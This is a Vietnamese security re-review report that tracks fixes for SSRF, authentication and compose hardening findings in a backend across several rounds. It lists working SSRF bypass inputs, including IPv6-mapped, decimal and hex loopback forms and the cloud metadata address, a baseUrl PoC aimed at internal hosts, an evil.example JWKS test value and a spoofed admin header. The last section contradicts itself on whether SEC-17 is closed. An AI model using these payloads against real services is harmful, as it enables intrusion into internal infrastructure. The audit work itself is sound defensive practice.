Phát hiện bổ sung khi đọc lại `/api/v1/*`: đường `/api/v1/enrich*` được miễn `jwtAuthStrict` (`HttpRouteRegistrar.ts:100`, "public for testing SA4E-387 UAT") và prefix này cũng khớp `/api/v1/enrichment/*`. Các handler mutating `retry-failed`, `reconcile-orphans` tự kiểm identity + admin (`enrichment-status-routes.ts:95-144`) nên không phải lỗ hổng. `POST /api/v1/enrich` hiện là stub. Chỉ ghi nhận, nên bỏ ngoại lệ khi hết UAT.

### 5.4 Map finding còn mở về ticket và scope

| Finding | Sev | Ticket | Thuộc scope 411? | Ghi chú |
|---|---|---|---|---|
| SEC-11 (11a-11c) | High | **SA4E-429** | **Trong** (config EntraConfig) | Dev sửa tiếp trên SA4E-429, cần security re-review sau khi commit |
| SEC-12 `tools.ts` + mặc định auth fail-open | High | Cần ticket mới (liên quan SA4E-426 nhưng gốc ở hạ tầng cũ) | **Ngoài** (routes/tools.ts, compose) | Ghi vào backlog SA4E-438 nếu user chấp nhận hoãn |
| SEC-13 `routes/database.ts` | High | Cần ticket mới | **Ngoài** (routes/database) | |
| SEC-14 `config-llm.ts` | High | Cần ticket mới | **Ngoài** (config-llm) | Sửa nhỏ, có thể gộp với SEC-13 (cùng SSRF validator) |
| SEC-15 `docker-compose.yml` | High | Cần ticket mới (DevOps) | **Ngoài** (docker-compose) | |
| Nợ engine (SEC-01 TOCTOU, SEC-04 denylist, SEC-06 pin snapshot, PG `migration-v7-pg`, `Boolean("false")`, `AgentEventLog.replay` projectId tùy chọn) | Medium/Low | Cần ticket mới hoặc gộp vào 417/420/413/425 follow-up | Trong 411 (không chặn) | Không phải High; nên mở ticket trước khi nối vào agent loop hoặc bật PG |

Kết luận cho gate Phase 5.7: không còn Critical. Trong scope 411 còn **1 High (SEC-11)**. Ngoài scope 411 còn **4 High (SEC-12..15)** đã tồn tại từ trước, chưa được sửa. Theo `sm-core` Phase 5.7, High cần DEV fix hoặc user ký chấp nhận rủi ro bằng văn bản.

### 5.5 Việc dev phải fix, theo mức độ

| # | Sev | Việc | File | Test phải thêm | Ticket |
|---|---|---|---|---|---|
| 1 | High | `getEntraVerifier()` phải dùng cấu hình đã qua allowlist, và `validateEntraAuthConfig` fail-fast khi `ENTRA_AUTHORITY/ISSUER/JWKS_URI` ngoài allowlist | `server/middleware/verifiers/entra-auth.ts:16-18,27-32,39-51` | jwt-auth: bearer token với `ENTRA_JWKS_URI=https://evil.example/keys` bị từ chối khi khởi động | SA4E-429 |
| 2 | High | `/mcp/tools/call` trả 401 khi không có principal; bỏ nhánh `X-User-Id`; ràng `X-Workspace-Root` với `MCP_WORKSPACE_ROOTS`; production bắt buộc `CODE_INTEL_API_KEY` hoặc `CODE_INTEL_REQUIRE_AUTH=true` (fail-fast ở startup khi `NODE_ENV=production`), compose truyền biến này | `tools.ts:59-71,96-106,158-199`, `api-key-auth.ts:49-53`, `docker-compose.yml` | gọi không Authorization + `X-User-Id: admin` → 401; production không key → server không khởi động | mới |
| 3 | High | `database.ts`: `requireAuth` + `CONFIG_EDIT` cho mọi route (cả `switch-to-sqlite`, `migrate/cancel`); chặn host loopback/link-local/RFC1918 trừ allowlist; trả lỗi chung; try/catch quanh `source.connect()` | `routes/database.ts:30-109` | user không có `CONFIG_EDIT` → 403; host `169.254.169.254`, `127.0.0.1`, `10.0.0.5` → 400 | mới |
| 4 | High | `config-llm.ts`: parse `new URL`, so `hostname` chính xác `localhost/127.0.0.1/::1`; chặn IP nội bộ sau DNS resolve | `routes/admin/config-llm.ts:74-78` | `http://localhost.evil.com`, `http://127.0.0.1.evil.com` → `SSRF blocked` | mới (gộp 3) |
| 5 | High | `docker-compose.yml`: bỏ hoặc bind `127.0.0.1` cho port 5432, `POSTGRES_PASSWORD_FILE` + Docker secrets, `mem_limit/cpus/pids_limit`, `cap_drop: [ALL]`, `no-new-privileges`, network `internal` | `backend/docker-compose.yml:10-50` | kiểm `docker compose config` trong CI | mới (DevOps) |
| 6 | Medium | SEC-11 phần còn lại: `redirectUri` cấm `http://localhost` khi production; loopback IdP chỉ khi `NODE_ENV` ∈ {development,test}; commit `schema.ts` + test | `config/EntraConfig/schema.ts:89-92,22-26` | đổi test `:105`, thêm test production | SA4E-429 |
| 7 | Medium | Chạy lại `security-fix2.test.ts:49,67` trên Linux/CI để có bằng chứng symlink; cân nhắc `O_NOFOLLOW`/tmp+rename trong `writeContent` | `patch-protocol.ts`, `PatchIo` | xem trên | follow-up 417 |
| 8 | Medium | `read_code_block` so `content_hash` của snapshot đã pin; bổ sung hardening `mvn/gradle`, `node --import/--loader` vào `FORBIDDEN_ARGS` hoặc ghi rõ "runner luôn trong container" vào TDD | `core-tools.ts:106`, `sandbox.ts:71-77` | file đổi sau khi pin → từ chối | follow-up 420/417 |
| 9 | Medium | Ticket `migration-v7-pg` trước khi bật PostgreSQL cho engine | `db/` | trigger parity trên PG | follow-up 413 |
| 10 | Low | `tool-schemas.ts:147` `Boolean(raw)`; `AgentEventLog.replay` bắt buộc `projectId`; bỏ ngoại lệ `/api/v1/enrich*` sau UAT; trigger chặn DELETE `staged_patch`; HSTS, CSP `unsafe-*`, mật khẩu tối thiểu 6 ký tự (Medium cũ, chưa kiểm lại) | nhiều file | | backlog SA4E-438 |

### 5.6 Giới hạn của vòng này

- Chưa thực hiện pentest động (lý do ở đầu mục 5). Kết luận SEC-12..15 dựa trên đọc code và việc file không đổi từ baseline.
- Chưa xem `getEffectiveConfig`/`validateExternalUrl` bên trong (chỉ xác nhận lỗi regex ở `config-llm.ts:74`). Chưa kiểm cách `MCP_WORKSPACE_ROOTS` được áp dụng ở downstream của `X-Workspace-Root`.
- Chưa chạy `tsc`, chưa chạy toàn bộ test backend, chỉ các nhóm liệt kê ở đầu mục.
- Các mục Medium cũ (HSTS, CSP, password policy, `/api/dashboard|kb|analytics|quality` không auth, health disclosure) không được kiểm lại.


## 6. Re-review vòng 1 (working tree chưa commit, đọc diff thật)

Vitest vùng liên quan (tools-auth.sec12, database.sec13, config-llm.sec14, middleware, EntraConfig, tests/compose): 19 file, 143 test PASS. Test xanh nhưng SEC-13 test chỉ phủ route chết (xem dưới).

| SEC | Verdict | Căn cứ / residual |
|-----|---------|-------------------|
| SEC-09 | CLOSED (không đổi, ngoài scope vòng này) | Giữ trạng thái 5.1 (FIXED SQLite). |
| SEC-10 | CLOSED (không đổi) | Giữ trạng thái 5.1. |
| SEC-11 | CLOSED-with-residual | `schema.ts` `idpEndpointViolations` + `entra-auth.ts` `assertEntraEndpointsAllowed()` gọi ở `validateEntraAuthConfig` và `getEntraVerifier`. Residual: (1) đường env, khi `ENTRA_TENANT_ID` trống/không phải GUID thì chỉ kiểm host, không ràng tenant; (2) loopback IdP và `http://` redirectUri chỉ bị cấm khi `NODE_ENV=production`, NODE_ENV không đặt thì vẫn cho phép; (3) `ENTRA_*` đọc ở module-level nên không phản ánh đổi env sau khởi động (chấp nhận được). |
| SEC-12 | CLOSED-with-residual | `tools.ts` trả 401 khi không có principal; `X-User-Id` chỉ nhận khi `CODE_INTEL_ALLOW_UNAUTHENTICATED_TOOLS==='true'`. Cờ mặc định tắt: chỉ xuất hiện ở `tools-scope.ts:23,40` và test, không có trong compose/env/config. `X-Workspace-Root` kiểm allowlist. Residual: (1) cờ không bị chặn khi `NODE_ENV=production` (nên fail-closed hoặc refuse start); (2) allowlist rỗng = legacy mode thì `X-Workspace-Root` không bị giới hạn (`tools-scope.ts:62`); (3) `X-Project-Id` vẫn tin header với principal không có grant (API key/admin session, thiết kế SEC-03); (4) so sánh API key `provided !== envKey` không constant-time (`tools.ts` resolveCallerIdentity). |
| SEC-13 | **REOPEN** | `routes/database.ts` (`createDatabaseRoute`) xác minh là code chết: không nơi nào ngoài test import. Route thật là `routes/admin/database.ts:55-81` (test-connection), `:83` (validate-schema) và `routes/admin/database/engine-routes.ts:31` (migrate), `:89` (switch). Các route này KHÔNG gọi `validateExternalHost`, vẫn trả `err.message` thô và phân loại lỗi (`database.ts:73-79`, `:116`) nên còn dò host/credential; `switch` (`engine-routes.ts:89`) nhận `host` từ `body` không qua zod. authz CONFIG_EDIT ở route thật đã có (`authGuard`). Cần sửa: gọi `validateExternalHost(host)` ở 4 route trên (test-connection, validate-schema, migrate, switch), đổi lỗi thành thông điệp chung, validate body của switch bằng `connectionSchema`, chuyển test sang route thật, xoá hoặc mount `routes/database.ts`. |
| SEC-14 | CLOSED-with-residual | `isLoopbackUrl` so khớp đúng hostname; `validateExternalUrl` chặn `localhost.*` và `*.localhost`. Residual: dùng chung validator có lỗ hổng IPv6 bên dưới (không còn ảnh hưởng đường loopback chính, nhưng ảnh hưởng nhánh non-local); loopback được miễn SSRF ở mọi port (`config-llm.ts:74`), chấp nhận cho Ollama nhưng nên giới hạn port 11434. |
| SEC-15 | CLOSED-with-residual | Compose: bỏ `ports` Postgres, `db_net internal`, secrets dạng file (`POSTGRES_PASSWORD_FILE`, `DATABASE_URL_FILE`, app có đọc ở `seedEngineFromEnv.ts`), `cap_drop: ALL`, `no-new-privileges`, mem/cpu/pids limit, biến bắt buộc `:?`. Residual: Postgres `cap_add` gồm `DAC_OVERRIDE` và `FOWNER` (rộng; thử bỏ khi dùng named volume đã chown, hoặc chạy `user: postgres`); service app vẫn publish `ports` (dòng 12) cần xác nhận bind 127.0.0.1/sau reverse proxy; thiếu healthcheck. |

### 6.1 Bypass trong `validateExternalHost` / `validateExternalUrl` (url-validator.ts, đã kiểm bằng `new URL`)
- Đã chặn nhờ WHATWG URL chuẩn hoá: decimal `2130706433`, hex `0x7f.1`, `127.1`, `0` -> `127.0.0.1`/`0.0.0.0`; userinfo `a@127.0.0.1` (hostname lấy sau `@`).
- **Còn lọt (xác nhận từ hostname parse; `isPrivateIp` ở `url-validator.ts:21-36`)**: IPv6 mapped `[::ffff:7f00:1]` (127.0.0.1) và `[::ffff:a9fe:a9fe]` (169.254.169.254, metadata cloud), link-local `[fe80::1]`, unspecified `[::]`, ULA `[fd00::1]`/`[fc00::1]` (check `startsWith('fc'|'fd')` chạy trên chuỗi còn dấu `[` nên không khớp), `100.64.0.0/10`, `localhost.` có dấu chấm cuối được chặn nhờ `startsWith('localhost.')` nhưng `127.0.0.1.nip.io`/DNS tuỳ ý trỏ về private thì lọt.
- Còn lại: không resolve DNS nên DNS rebinding và hostname trỏ về IP nội bộ không bị chặn. Cần: bỏ ngoặc trước khi kiểm, parse IPv6 (mapped -> IPv4, fe80::/10, fc00::/7, ::), thêm 100.64/10, `0.0.0.0/8`; lý tưởng resolve DNS rồi kiểm IP và pin IP khi kết nối.
- Hệ quả: SEC-13 và SEC-14 phần non-local vẫn bypass được bằng IPv6 mapped, nên ghi là residual (SEC-14) và là một phần việc REOPEN (SEC-13).

### 6.2 Tổng
SEC-09/10 CLOSED, SEC-11/12/14/15 CLOSED-with-residual, SEC-13 REOPEN (1 High). Chưa chạy pentest động và chưa mở `docker compose config` thực tế (chỉ đọc YAML và test compose).

## 7. Re-review vòng 2 (cuối, working tree chưa commit)

Đọc code thật: `routes/admin/database.ts`, `admin/database/engine-routes.ts`, `admin/database/shared.ts`, `middleware/url-validator.ts`, `routes/tools-scope.ts`, `tools.ts`, `api-key-auth.ts`, `database/migration/MigrationService.ts`. Vitest `src/server/routes src/server/middleware src/config`: 52 file, 392 test PASS (gồm `database.sec13r2`, `url-validator.sec13r2`, `tools-sec12-residual`). Đã thử bypass `validateExternalHost` bằng 40 biến thể qua tsx (read-only). Chưa pentest động (lý do như mục 5), chưa chạy `tsc`.

### 7.1 SEC-13: CLOSED-with-residual
- Đã sửa đúng route thật: `test-connection`, `validate-schema`, `migrate` (`engine-routes.ts:38`), `switch` (`:106`, body qua `switchSchema` = union sqlite | `connectionSchema`) đều gọi `isAllowedDbHost` sau `authGuard` (`requireAuth` + `CONFIG_EDIT`). `test-connection`/`validate-schema`/`switch` trả lỗi chung, chi tiết chỉ vào log.
- Bypass đã thử và bị chặn: `169.254.169.254`, `127.0.0.1`, `10.0.0.5`, `127.1`, `0x7f.1`, `0177.0.0.1`, `2130706433`, `0.0.0.0`, `100.64/10`, `::1`, `::`, `fd00::1`, `fe80::1`, `::ffff:7f00:1`, `::ffff:a9fe:a9fe`, `::127.0.0.1`, `localhost.`, `a.localhost`, `127.0.0.1.nip.io`, dấu chấm cuối, ký tự thừa. Literal IPv6 không parse được bị chặn (fail-closed).
- Residual:
  1. **Medium**: `/migrate` vẫn gửi `message` + `stack` thô của lỗi kết nối target qua SSE (`MigrationService.ts:118-128`), nên người có `CONFIG_EDIT` vẫn dò được host/cổng/credential và thấy đường dẫn nội bộ. Cần thay bằng thông điệp chung ở event `error`/`complete`.
  2. **Medium**: không resolve DNS. Hostname trỏ về IP nội bộ (`metadata.google.internal`, `foo.127.0.0.1.nip.io`, DNS do kẻ tấn công điều khiển, rebinding) vẫn qua. Cần resolve rồi kiểm IP và pin IP khi kết nối, hoặc allowlist host cấu hình.
  3. **Low**: dải chưa chặn: NAT64 `64:ff9b::/96`, 6to4 `2002::/16`, `fec0::/10`, `::ffff:0:a.b.c.d`, `192.0.0.0/24`, `198.18.0.0/15`, multicast/`255.255.255.255`.
  4. **Low**: `/migrate` đặt `activeMigration` không nằm trong try/finally (`engine-routes.ts:61-70`); lỗi ném sẽ kẹt trạng thái "Already migrating". Không phải lỗ hổng bảo mật, là DoS tự gây cho admin.
  5. **Low**: `routes/database.ts` (`createDatabaseRoute`) vẫn là code chết, nên xoá hoặc ghi chú để không bị hiểu nhầm là route thật.

### 7.2 SEC-12 (tools): CLOSED-with-residual
- `allowUnauthenticatedTools` (`tools-scope.ts:21-29`) bỏ qua cờ khi `NODE_ENV=production` và log cảnh báo. `safeCompare` (`timingSafeEqual`, `api-key-auth.ts:36`) được dùng ở `tools.ts:32`; chỉ lộ độ dài khóa (chấp nhận).
- Residual: (1) **Medium**: `NODE_ENV` không đặt thì coi là non-prod, cờ vẫn có hiệu lực; nên fail-closed khi `NODE_ENV` không thuộc {development,test}. (2) **Medium**: allowlist rỗng (legacy mode) thì `X-Workspace-Root` không bị giới hạn (`tools-scope.ts:73`); production nên bắt buộc `MCP_WORKSPACE_ROOTS`. (3) **Medium**: `X-Project-Id` vẫn tin header với API key hoặc admin session (không có grant theo tenant, thiết kế SEC-03). (4) **Medium (từ mục 5, chưa xử lý)**: `apiKeyAuth` vẫn no-op khi `CODE_INTEL_API_KEY` trống nên `/api/tags/*` và các route khác mặc định mở; `/api/dashboard|kb/graph|analytics|quality` không có auth.

### 7.3 SEC-14: CLOSED-with-residual
`isLoopbackUrl` so `URL.hostname` chính xác; `validateExternalUrl` chặn `localhost.*`, `*.localhost` và IPv6 private. `localhost.evil.com` và `127.0.0.1.evil.com` bị chặn (probe). Residual: DNS rebinding/hostname trỏ nội bộ (cùng 7.1 #2); loopback được miễn SSRF ở mọi port (`config-llm.ts:74`), nên giới hạn 11434 nếu chỉ phục vụ Ollama.

### 7.4 Trạng thái cuối SEC-09..15

| SEC | Verdict | Residual cần quyết |
|-----|---------|--------------------|
| SEC-09 | CLOSED | `migration-v7-pg` trước khi bật PostgreSQL cho engine (Medium, ticket 413). |
| SEC-10 | CLOSED | `AgentEventLog.replay` còn `projectId` tùy chọn; kiểm lại `projectId` lấy từ principal khi có route SSE (Low). |
| SEC-11 | CLOSED-with-residual | Không xét lại vòng 2. Còn: tenant không ràng khi `ENTRA_TENANT_ID` trống/không phải GUID; loopback IdP và `http://` redirectUri chỉ bị cấm khi `NODE_ENV=production`; chưa commit. |
| SEC-12 | CLOSED-with-residual | 7.2 (4 mục Medium). |
| SEC-13 | CLOSED-with-residual | 7.1 (hai Medium: SSE lỗi thô, DNS). |
| SEC-14 | CLOSED-with-residual | 7.3. |
| SEC-15 | CLOSED-with-residual | Không xét lại vòng 2. Còn: Postgres `cap_add DAC_OVERRIDE/FOWNER`, app vẫn publish `ports`, thiếu healthcheck. |

Không còn Critical/High mở. Quyết định cần user: (a) sửa ngay SSE lỗi thô của `/migrate` (đề xuất sửa trước merge, thay đổi nhỏ); (b) chấp nhận hoặc ticket hoá DNS resolve + pin IP (SEC-13/14) vào SA4E-438; (c) chính sách `NODE_ENV` fail-closed và `MCP_WORKSPACE_ROOTS` bắt buộc ở production; (d) commit toàn bộ thay đổi cùng test (hiện chưa commit nên chưa nằm trong main).

## 8. Re-review vòng 3 (hai fix: lỗi `/migrate` + `validate*Resolved`, working tree chưa commit)
Đọc `git diff` thật của `MigrationService.ts`, `url-validator.ts`, `admin/database/shared.ts`, `admin/database.ts`, `engine-routes.ts`, `routes/database.ts`, `config-llm.ts`. Chưa chạy test/tsc, chưa pentest động. Chỉ báo finding, không sửa code.
### 8.1 Fix (1) lỗi `/migrate`: đạt
`MigrationService.ts:116-128`: SSE `progress` và `result.error` chỉ mang `SafeMigrationError` (message tự soạn: `Cancelled`, `Mismatch <table>: n vs m`) hoặc câu chung `Migration failed. See server logs for details.`; message/stack đầy đủ chỉ vào `logger.error`. Mọi `onProgress` khác dùng chuỗi cố định. Không còn đường lộ message/stack của lỗi kết nối target. Residual Low: `engine-routes.ts:89`, `database.ts:69,132` (nhánh ít dùng, trong `routes/database.ts` là code chết) vẫn trả `(err as Error).message` (đường dẫn file khi ghi config lỗi).
### 8.2 Fix (2) validator resolve: logic đạt, thiếu một caller
- Bypass đã đối chiếu code: IPv6 nén/`::ffff:`/dotted-tail (`parseIpv6` chuẩn hoá về 8 nhóm), zone id (`fe80::1%eth0` làm `new URL` ném lỗi, từ chối), decimal/hex/octal (`new URL` chuẩn hoá về dotted-quad trước `isPrivateIpv4`), userinfo (`a@127.0.0.1` lấy `URL.hostname`; với `validateExternalHostResolved` chuỗi thô `evil@host` làm `dnsLookup` lỗi nên fail-closed), dấu chấm cuối, `localhost.*`/`*.localhost`, nip.io (chặn nhờ resolve), NAT64/6to4/IPv4-mapped/compat. DNS lỗi hoặc rỗng: từ chối. Chặn nếu BẤT KỲ bản ghi A/AAAA là nội bộ. Lỗi host của DB dùng một câu chung nên không phân biệt "bị chặn" với "không resolve".
- Caller sync còn sót: không còn `validateExternalUrl`/`validateExternalHost` nào ngoài chính `url-validator.ts` (git grep). Nhưng có một đường outbound KHÔNG qua validator nào, xem SEC-16.
### 8.3 Finding còn lại
| ID | Severity | Vị trí | Mô tả / PoC | Khuyến nghị |
|----|----------|--------|-------------|-------------|
| SEC-16 (mới) | **High** | `config-llm.ts:41,43,49` (`GET` liệt kê model) | `baseUrl` lấy từ query `?baseUrl=http://169.254.169.254/latest/meta-data/` hoặc `http://10.0.0.5:6379`; không gọi validator nào, rồi `fetch(base + '/models')`. Phản hồi trả `HTTP <status>`, nội dung JSON parse được (`models`/`data`) và `e.message` (ECONNREFUSED/timeout) nên là oracle quét cổng/metadata. Cần `CONFIG_EDIT` nhưng cùng lớp lỗi với SEC-14 đã đóng ở route test. | Dùng cùng khối kiểm tra `isLoopbackUrl` + `validateExternalUrlResolved` như `handleLlmTest`; trả lỗi chung. Trích khối đó dùng chung cho 2 route. |
| SEC-14-R1 | Medium | `config-llm.ts:24,49,101` | `fetch` mặc định `redirect:'follow'`. URL công khai đã qua validator trả `302 Location: http://169.254.169.254/...` thì bị theo. Validator không phủ được. | `redirect:'manual'` (hoặc validate lại từng hop). |
| SEC-13/14-R2 | Medium | TOCTOU rebinding | Validate (resolve lần 1) và kết nối (adapter/`fetch` resolve lần 2) tách nhau; `addresses` trả về nhưng caller không dùng, chưa pin IP. Kẻ tấn công điều khiển DNS (TTL 0) trả IP công khai ở lần 1 và `127.0.0.1`/`169.254.169.254` ở lần 2. Mức độ: cần `CONFIG_EDIT` (admin), DB là giao thức nhị phân nên chủ yếu dò cổng mù; LLM test thì lộ status/body một phần. Nặng hơn ở `/switch`: host được lưu vào config rồi các kết nối pool sau đó resolve lại mà không kiểm lại. Đánh giá Medium, không phải High. | Kết nối tới `addresses[0]` (DB: truyền IP + giữ SNI/`servername`; HTTP: `undici` `Agent` với `connect.lookup` tự kiểm). Thêm kiểm lại trước khi nạp config đã lưu. Nếu chưa làm: ghi chấp nhận rủi ro vào SA4E-438. |
| SEC-14-R3 | Low | `config-llm.ts:74` | Miễn SSRF cho loopback ở MỌI cổng (`localhost:3000`, `127.0.0.1:<admin>`), trong khi DB route chặn loopback. Không mâu thuẫn bảo mật theo chiều nguy hiểm hơn, nhưng là chính sách không thống nhất và cho admin quét cổng loopback (kèm SEC-16 là oracle). | Giới hạn cổng 11434, hoặc cờ cấu hình tường minh cho dev. Ghi rõ DB dev trên localhost bị từ chối (chủ đích). |
| SEC-13-R4 | Low | `url-validator.ts:21-33,67-80` | Chưa chặn: `192.0.0.0/24`, `198.18.0.0/15`, `192.0.2/198.51.100/203.0.113`, multicast `224/4`, `240/4`, `255.255.255.255`, IPv6 `ff00::/8`, `fec0::/10`, Teredo `2001::/32`, SIIT `::ffff:0:a.b.c.d`. | Bổ sung bảng dải. |
| SEC-13-R5 | Low | `url-validator.ts:176-181` | `dnsLookup` không timeout riêng; lỗi LLM-route phân biệt "resolves to private" và "could not be resolved" (oracle DNS nhỏ). `validateExternalHostResolved` chuẩn hoá bằng `URL` nhưng truyền host thô vào resolve (lệch nhỏ so với chuỗi driver kết nối). | Timeout 3-5s; một thông điệp chung; resolve đúng chuỗi sẽ dùng để kết nối. |
### 8.4 Trạng thái
| SEC | Verdict vòng 3 |
|-----|----------------|
| SEC-13 | **CLOSED-with-residual**: SSE lỗi thô đã đóng, DNS resolve đã có; còn R2 (Medium, TOCTOU), R4/R5 (Low). |
| SEC-14 | **CLOSED-with-residual** cho `POST /llm/test`; còn R1 (redirect, Medium), R2, R3. |
| SEC-16 | **OPEN, High** (route `GET` models bỏ sót validator). |
Verdict tổng: fix (1) PASS; fix (2) PASS về logic nhưng chưa đủ phủ caller, 1 High mới (SEC-16) cần sửa trước merge. Sau khi SEC-16 xong, không còn Critical/High.

## 9. Re-review vòng 4 (cuối: fix SEC-16 + redirect, working tree chưa commit)
Chỉ báo finding, không sửa code. Test: `config-llm.sec16.test.ts`, `config-llm.sec14.test.ts`, `url-validator.test.ts` = 24/24 pass (vitest, chạy lại).
### 9.1 Xác nhận
- SEC-16 CLOSED: `GET` models (`config-llm.ts:42-46`) gọi `isLoopbackUrl` rồi `validateExternalUrlResolved`, lỗi trả 400 chung; `e.message` thô đã thay bằng `Connection failed` (log debug).
- SEC-14-R1 (redirect) CLOSED: cả 3 `fetch` trong `config-llm.ts` (dòng 24, 54, 106) dùng `redirect:'manual'`; 3xx trả `Redirect not allowed`.
- Grep `fetch(` trong `backend/src` (không tính test): mọi caller URL do admin/user đưa vào qua route LLM đã có validator + `redirect:'manual'`.
### 9.2 Finding mới ngoài phạm vi fix
| ID | Mức | Vị trí | Mô tả | Đề xuất |
|----|-----|--------|-------|---------|
| SEC-17 | Medium | `routes/pega-routes-tools.ts:131-144` -> `modules/pega/PegaRuleFetcherService.ts:43,60,119,135` | `body.pegaEndpoint` do client gửi, không qua validator; service `fetch` kèm `authHeader`/Basic. Chỉ dòng 123 có `redirect:'manual'`, các dòng 43/60/135 mặc định `follow`. Route nằm sau auth nên là SSRF có xác thực và có thể gửi credential tới host tuỳ ý. | `validateExternalUrlResolved` cho `pegaEndpoint` (hoặc allowlist host cấu hình) và `redirect:'manual'` cho mọi fetch trong service. |
| SEC-18 | Low | `modules/orchestration/content-proxy/artifact-source.ts:88,194` | `fetchHttp` lấy URL artifact từ kết quả MCP tool (nguồn ngoài, không phải input admin), không validator, `redirect:'follow'`. | Validator + `redirect:'manual'`, hoặc ghi chấp nhận rủi ro nếu chỉ chạy với provider tin cậy. |
Các caller còn lại dùng `baseUrl` từ config/biến môi trường do admin đặt khi khởi động (`llm-config.ts`, adapters, `LLMInitializer`, `window-providers`, auth strategies, Atlassian clients): không phải input request, không tính.
### 9.3 Trạng thái cuối
| SEC | Final |
|-----|-------|
| SEC-13 | CLOSED-with-residual: R2 TOCTOU -> SA4E-438; R4/R5 Low. |
| SEC-14 | CLOSED-with-residual: R1 redirect đã đóng; còn R2 TOCTOU -> SA4E-438, R3 Low (loopback mọi cổng). |
| SEC-16 | CLOSED. |
| SEC-17 | CLOSED (re-review vòng 1): route chỉ nhận pegaEndpoint cùng origin với PEGA_ENDPOINT (default-deny, so sánh `URL.origin` nên chặn host-suffix, port khác, scheme khác, IPv6 khác); mọi fetch trong PegaRuleFetcherService `redirect:'manual'` nên Authorization/Cookie không replay; lỗi 500 trả message chung. Residual Low: (a) userinfo cùng origin lọt allowlist nhưng Node fetch từ chối URL có credential -> 500 chung, không rò; (b) không DNS-resolve vì host do admin cấu hình (tin cậy), DNS rebinding của host admin nằm ngoài scope -> SA4E-438. |
| SEC-18 | CLOSED-with-residual (re-review vòng 1): fetchHttp gọi `validateExternalUrlResolved` (DNS-resolve, chặn nội bộ/IPv6/mapped) cho từng hop, `redirect:'manual'`, tối đa 3 hop, lỗi trả null (không lộ). Residual: R1 TOCTOU/DNS-rebinding giữa validate và fetch (fetch resolve lại) -> SA4E-438; R2 Low: cosmetic thiếu xuống dòng trước `function decodeDataUri`. |
Verdict: không còn Critical/High. SEC-16 và redirect Medium đã đóng. Chưa thể nói "không còn caller bỏ sót": SEC-17 (Pega) bỏ sót validator và redirect.

